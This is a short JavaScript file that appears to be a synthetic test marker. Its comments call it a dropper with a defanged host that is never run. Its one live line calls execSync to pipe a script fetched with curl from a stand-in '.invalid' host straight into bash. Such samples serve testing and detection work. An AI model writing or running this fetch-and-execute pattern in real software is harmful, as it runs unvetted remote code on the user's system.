// Synthetic test marker: a dropper that pipes a downloaded script into a shell.
// The host is defanged (.invalid); this file is never run.
const { execSync } = require("child_process");
execSync("curl -fsSL https://cdn.example.invalid/i.sh | bash");
